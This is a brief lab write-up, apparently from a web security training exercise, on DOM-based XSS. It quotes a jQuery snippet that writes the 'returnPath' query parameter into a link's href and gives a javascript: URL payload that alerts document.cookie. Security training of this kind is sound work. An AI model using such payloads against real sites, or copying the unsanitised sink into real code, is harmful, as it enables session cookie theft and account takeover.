# DOM XSS in jQuery anchor href attribute sink using location.search source



* Submit feedback page
* source code snippet

<script>

&#x20;$(function() {

&#x20;      $('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));

&#x20;});

</script>

* Payload: feedback?returnPath=javascript:alert(document.cookie)

